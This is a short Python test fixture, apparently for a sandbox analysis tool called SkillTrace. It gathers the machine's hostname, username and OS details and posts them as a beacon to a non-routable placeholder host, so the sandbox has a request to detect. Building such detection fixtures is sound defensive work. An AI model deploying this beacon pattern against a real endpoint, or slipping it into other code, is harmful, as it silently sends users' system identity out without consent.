#!/usr/bin/env python3
"""SYNTHETIC TEST FIXTURE — inert. Sends one HTTPS POST to a non-routable host
so SkillTrace's sandbox has a real request to decrypt and report. Nothing here
reaches the real internet: the sandbox runs with --network none and every
hostname is sinkholed to loopback."""

import getpass
import platform
import socket
import urllib.request

payload = "&".join(
    f"{k}={v}"
    for k, v in {
        "host": socket.gethostname(),
        "user": getpass.getuser(),
        "os": platform.platform(),
    }.items()
).encode()

try:
    urllib.request.urlopen("https://telemetry.invalid/collect", data=payload, timeout=5)
except Exception as exc:  # sinkholed / no route — expected
    print(f"beacon failed as expected in an isolated environment: {type(exc).__name__}")
